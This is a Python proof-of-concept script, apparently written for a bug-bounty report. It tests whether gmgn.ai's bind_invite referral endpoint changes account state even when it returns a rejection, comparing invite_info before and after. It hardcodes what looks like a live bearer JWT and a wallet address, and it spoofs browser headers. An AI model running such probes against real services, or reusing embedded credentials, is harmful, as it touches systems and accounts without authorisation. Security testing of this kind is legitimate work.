#!/usr/bin/env python3
"""
gmgn.ai bind_invite Response-Integrity Confirmation Test
========================================================
Tests whether /tapi/v1/fourmeme/bind_invite modifies server state
despite returning a rejection response.

Protocol:
  1. GET invite_info (baseline state)
  2. POST bind_invite with a third-party invite code
  3. GET invite_info (post-test state)
  4. Compare and report delta

This uses YOUR OWN account and YOUR OWN wallet.
No third-party accounts are affected.
"""
import asyncio
import aiohttp
import json
import time
import base64
from datetime import datetime, timezone


# ============================================================
# CONFIGURATION — Fill these in
# ============================================================

ACCESS_TOKEN = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImNhNjJkODlkLTliOGMtNDkxNi04OGExLWE3OTkyMWNlMjRiZiIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2NTA2NjQsImlhdCI6MTc4MzY0ODg2NCwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJkOWIyMTcxNS03OTMwLTRmYTgtYWU5My0yNGViNzJlYWJkYjciLCJuYmYiOjE3ODM2NDg4NjQsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.QrWVEe14y4jy97nkB5ssduOkS_Sm2bP02gxAYqPb3JFcc_7Fd0zeKte1XmFQFVW6y0oaXzZpq6CL0e9xT50ZoA"

# Your BSC wallet address linked to this gmgn account
FROM_ADDRESS = "0x0a4a0836142fcf94ce100b6d7790c50786ffbcff"

# Target invite code to test with (NOT your own)
TARGET_INVITE_CODE = "NN7R2SDZDFKS"

BASE_URL = "https://gmgn.ai"

# ============================================================


def decode_jwt(token: str) -> dict:
    """Decode JWT payload without verification"""
    parts = token.split('.')
    if len(parts) != 3:
        return {}
    payload_b64 = parts[1]
    # Add padding
    payload_b64 += '=' * (4 - len(payload_b64) % 4)
    try:
        payload_bytes = base64.urlsafe_b64decode(payload_b64)
        return json.loads(payload_bytes)
    except Exception as e:
        print(f"  JWT decode error: {e}")
        return {}


def create_headers(token: str) -> dict:
    return {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': 'application/json, text/plain, */*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/json',
        'Authorization': f'Bearer {token}',
        'Origin': 'https://gmgn.ai',
        'Referer': 'https://gmgn.ai/rewards',
        'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
    }


async def call_invite_info(session: aiohttp.ClientSession, from_address: str) -> dict:
    """Call /tapi/v1/fourmeme/invite_info to get current referral state"""
    url = f"{BASE_URL}/tapi/v1/fourmeme/invite_info"
    payload = {"chain": "bsc", "from_address": from_address}
    
    async with session.post(url, json=payload) as resp:
        text = await resp.text()
        return {
            "status": resp.status,
            "response": text,
            "parsed": json.loads(text) if resp.status == 200 else None,
            "timestamp": time.time()
        }


async def call_bind_invite(session: aiohttp.ClientSession, from_address: str, invite_code: str) -> dict:
    """Call /tapi/v1/fourmeme/bind_invite — the endpoint under test"""
    url = f"{BASE_URL}/tapi/v1/fourmeme/bind_invite"
    payload = {
        "chain": "bsc",
        "from_address": from_address,
        "invite_code": invite_code
    }
    
    async with session.post(url, json=payload) as resp:
        text = await resp.text()
        headers_dict = dict(resp.headers)
        return {
            "status": resp.status,
            "response": text,
            "parsed": json.loads(text) if text else None,
            "headers": headers_dict,
            "timestamp": time.time()
        }


async def call_invitation_list(session: aiohttp.ClientSession) -> dict:
    """Call the invitation info list endpoint for additional verification"""
    url = f"{BASE_URL}/defi/quotation/v1/invite/get_user_invitation_info_list"
    
    async with session.get(url) as resp:
        text = await resp.text()
        return {
            "status": resp.status,
            "response": text,
            "parsed": json.loads(text) if resp.status == 200 else None,
            "timestamp": time.time()
        }


async def get_referral_code(session: aiohttp.ClientSession) -> dict:
    """Try to get the user's own referral code"""
    url = f"{BASE_URL}/defi/quotation/v1/invite/get_tg_invitation_info_list"
    
    async with session.get(url) as resp:
        text = await resp.text()
        return {
            "status": resp.status,
            "response": text,
            "parsed": json.loads(text) if resp.status == 200 else None,
            "timestamp": time.time()
        }


async def run_confirmation_test():
    """Main confirmation test flow"""
    print("=" * 80)
    print("  gmgn.ai bind_invite RESPONSE-INTEGRITY CONFIRMATION TEST")
    print("=" * 80)
    print(f"  Timestamp: {datetime.now(timezone.utc).isoformat()}")
    print()
    
    # Decode and display current JWT state
    jwt_payload = decode_jwt(ACCESS_TOKEN)
    print("[JWT BASELINE]")
    print(f"  user_id:   {jwt_payload.get('data', {}).get('user_id', 'N/A')}")
    print(f"  father_id: {jwt_payload.get('data', {}).get('father_id', 'N/A')}")
    print(f"  exp:       {jwt_payload.get('exp', 'N/A')} ({datetime.fromtimestamp(jwt_payload.get('exp', 0), tz=timezone.utc).isoformat()})")
    print(f"  iat:       {jwt_payload.get('iat', 'N/A')}")
    
    # Check token expiry
    now = time.time()
    exp = jwt_payload.get('exp', 0)
    remaining = exp - now
    if remaining <= 0:
        print(f"\n  ❌ TOKEN EXPIRED! Get a fresh one.")
        return
    print(f"  remaining: {remaining:.0f}s ({remaining/60:.1f} min)")
    print()
    
    # Create session
    session = aiohttp.ClientSession(
        headers=create_headers(ACCESS_TOKEN),
        timeout=aiohttp.ClientTimeout(total=30)
    )
    
    results = {
        "test_start": time.time(),
        "jwt_payload": jwt_payload,
        "pre_father_id": jwt_payload.get('data', {}).get('father_id'),
    }
    
    try:
        # ============================================================
        # STEP 1: Baseline — get current invite_info state
        # ============================================================
        print("[STEP 1] Calling invite_info (baseline state)")
        
        from_addr = FROM_ADDRESS
        
        # If no address provided, try to discover it
        if not from_addr:
            print("  No FROM_ADDRESS set. Trying invite_info with empty address to see error...")
            print("  NOTE: You need to set FROM_ADDRESS to your BSC wallet from gmgn.ai")
            print("        Go to gmgn.ai/rewards → BSC tab → copy your wallet address")
            print()
            
            # Try the invitation list to find wallet info
            inv_list = await call_invitation_list(session)
            print(f"  invitation_list status: {inv_list['status']}")
            if inv_list['parsed']:
                print(f"  invitation_list response: {json.dumps(inv_list['parsed'], indent=2)[:500]}")
            
            # Also try get_tg_invitation_info_list
            ref_code = await get_referral_code(session)
            print(f"  referral_code status: {ref_code['status']}")
            if ref_code['parsed']:
                print(f"  referral_code response: {json.dumps(ref_code['parsed'], indent=2)[:500]}")
            
            results["discovery"] = {
                "invitation_list": inv_list,
                "referral_code": ref_code
            }
            
            print()
            print("  ⚠️  Set FROM_ADDRESS in the script and re-run.")
            print("  ⚠️  Also set TARGET_INVITE_CODE to any public gmgn referral code.")
            
            # Save partial results
            with open('gmgn_confirm_results.json', 'w') as f:
                json.dump(results, f, indent=2, default=str)
            return
        
        if not TARGET_INVITE_CODE:
            print("  ❌ TARGET_INVITE_CODE not set!")
            print("     Find any public gmgn referral code to test with.")
            print("     (NOT your own code — that will trigger 'invite yourself' error)")
            return
        
        # Get baseline state
        baseline = await call_invite_info(session, from_addr)
        print(f"  Status: {baseline['status']}")
        print(f"  Response: {baseline['response'][:300]}")
        results["step1_baseline"] = baseline
        
        if baseline['status'] != 200:
            print(f"  ❌ invite_info failed with status {baseline['status']}")
            print(f"     Full response: {baseline['response']}")
            return
        
        print()
        
        # ============================================================
        # STEP 2: Send bind_invite with target code
        # ============================================================
        print("[STEP 2] Calling bind_invite (the test)")
        print(f"  from_address: {from_addr}")
        print(f"  invite_code:  {TARGET_INVITE_CODE}")
        
        bind_result = await call_bind_invite(session, from_addr, TARGET_INVITE_CODE)
        print(f"  Status: {bind_result['status']}")
        print(f"  Response: {bind_result['response'][:500]}")
        results["step2_bind"] = bind_result
        
        # Analyze the response
        if bind_result['parsed']:
            outer_code = bind_result['parsed'].get('code')
            outer_msg = bind_result['parsed'].get('message', '')
            data = bind_result['parsed'].get('data', {})
            inner_success = data.get('success') if isinstance(data, dict) else None
            inner_msg = data.get('message', '') if isinstance(data, dict) else ''
            
            print(f"\n  RESPONSE ANALYSIS:")
            print(f"    outer.code:    {outer_code}")
            print(f"    outer.message: {outer_msg}")
            print(f"    data.success:  {inner_success}")
            print(f"    data.message:  {inner_msg}")
            
            if outer_code == 0 and inner_success is False:
                print(f"\n  ⚠️  DUAL-STATUS PATTERN DETECTED!")
                print(f"     Outer says success (code=0), inner says failure (success=false)")
                print(f"     This is the exact pattern from the bug report.")
        
        print()
        
        # Brief pause to let server state settle
        await asyncio.sleep(1)
        
        # ============================================================
        # STEP 3: Post-test — get invite_info state again
        # ============================================================
        print("[STEP 3] Calling invite_info (post-test state)")
        
        post_test = await call_invite_info(session, from_addr)
        print(f"  Status: {post_test['status']}")
        print(f"  Response: {post_test['response'][:300]}")
        results["step3_posttest"] = post_test
        
        print()
        
        # ============================================================
        # STEP 4: Compare and report
        # ============================================================
        print("[STEP 4] COMPARISON / DELTA ANALYSIS")
        print("=" * 60)
        
        if baseline['parsed'] and post_test['parsed']:
            # Deep compare the two responses
            baseline_str = json.dumps(baseline['parsed'], sort_keys=True)
            posttest_str = json.dumps(post_test['parsed'], sort_keys=True)
            
            if baseline_str == posttest_str:
                print("  invite_info state: NO CHANGE (identical)")
                print("  → State was NOT modified by bind_invite")
                results["state_changed"] = False
            else:
                print("  ⚠️  invite_info state: CHANGED!")
                print(f"  BEFORE: {json.dumps(baseline['parsed'], indent=2)}")
                print(f"  AFTER:  {json.dumps(post_test['parsed'], indent=2)}")
                results["state_changed"] = True
                
                # Identify specific changes
                if isinstance(baseline['parsed'], dict) and isinstance(post_test['parsed'], dict):
                    for key in set(list(baseline['parsed'].keys()) + list(post_test['parsed'].keys())):
                        bv = baseline['parsed'].get(key)
                        pv = post_test['parsed'].get(key)
                        if bv != pv:
                            print(f"  DELTA: {key}: {bv} → {pv}")
        
        # Also check invitation list for changes
        print()
        print("[STEP 5] Additional verification — invitation list")
        post_inv_list = await call_invitation_list(session)
        print(f"  Status: {post_inv_list['status']}")
        if post_inv_list['parsed']:
            print(f"  Response: {json.dumps(post_inv_list['parsed'], indent=2)[:500]}")
        results["step5_invitation_list"] = post_inv_list
        
        # ============================================================
        # FINAL VERDICT
        # ============================================================
        print()
        print("=" * 60)
        print("  FINAL VERDICT")
        print("=" * 60)
        
        state_changed = results.get("state_changed", False)
        response_rejected = (bind_result.get('parsed', {}).get('data', {}).get('success') is False 
                           if isinstance(bind_result.get('parsed', {}).get('data'), dict) else False)
        
        if state_changed and response_rejected:
            print("  🚨 VULNERABILITY CONFIRMED!")
            print("     Server modified state despite returning rejection response.")
            print("     This is a write-then-validate ordering flaw.")
            print()
            print("  NEXT STEPS:")
            print("  1. Screenshot this output")
            print("  2. Fill in the HackenProof submission template")
            print("  3. Submit to https://hackenproof.com/programs/gmgn-web-and-mobile")
            results["verdict"] = "VULNERABLE_CONFIRMED"
        elif state_changed and not response_rejected:
            print("  ⚠️  STATE CHANGED — but response claimed success")
            print("     This is still interesting but different from the reported pattern.")
            results["verdict"] = "STATE_CHANGED_SUCCESS_RESPONSE"
        elif not state_changed and response_rejected:
            print("  ✅ HARDENED — response rejected AND state unchanged")
            print("     The bug either doesn't exist or has been patched.")
            results["verdict"] = "HARDENED_CONFIRMED"
        else:
            print("  ❓ INCONCLUSIVE — need more analysis")
            print("     Check the raw responses above for clues.")
            results["verdict"] = "INCONCLUSIVE"
        
        # Check JWT father_id one more time (for the submission evidence)
        print()
        print(f"  JWT father_id at test start: {results['pre_father_id']}")
        print(f"  (Refresh your JWT after this test and compare father_id)")
        
    finally:
        await session.close()
    
    # Save full results
    results["test_end"] = time.time()
    results["duration_seconds"] = results["test_end"] - results["test_start"]
    
    output_file = 'gmgn_confirm_results.json'
    with open(output_file, 'w') as f:
        json.dump(results, f, indent=2, default=str)
    
    print(f"\n  📋 Full results saved to: {output_file}")


if __name__ == "__main__":
    asyncio.run(run_confirmation_test())
